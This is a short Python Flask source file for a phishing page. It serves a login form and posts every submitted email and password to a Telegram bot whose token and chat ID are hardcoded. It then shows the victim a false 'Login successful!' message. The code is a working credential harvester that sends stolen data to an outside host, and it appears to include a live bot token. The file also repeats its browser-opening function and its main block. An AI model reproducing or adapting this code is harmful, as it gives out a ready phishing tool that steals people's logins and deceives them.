from flask import Flask, request, render_template
import requests
import webbrowser
import threading

app = Flask(__name__)

BOT_TOKEN = "8061724875:AAFYpgNP-1ZaWIkR1HTqTygCBKmcPLwYHTw"
CHAT_ID = "8374462954"

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/send", methods=["POST"])
def send():
    email = request.form["email"]
    password = request.form["password"]
    

    text = f"New Form Submission:\n\nEmail: {email}\npassword: {password}"

    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {"chat_id": CHAT_ID, "text": text}

    requests.post(url, data=data)

    return "Login successful!"

# Auto-open browser
def open_browser():
    webbrowser.open_new("http://127.0.0.1:5000")

if __name__ == "__main__":
    threading.Timer(1.5, open_browser).start()
    app.run(host='127.0.0.1', port=5000, debug=True)

# ------------------------
# Auto-open browser feature
# ------------------------
def open_browser():
    webbrowser.open_new("http://127.0.0.1:5000")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
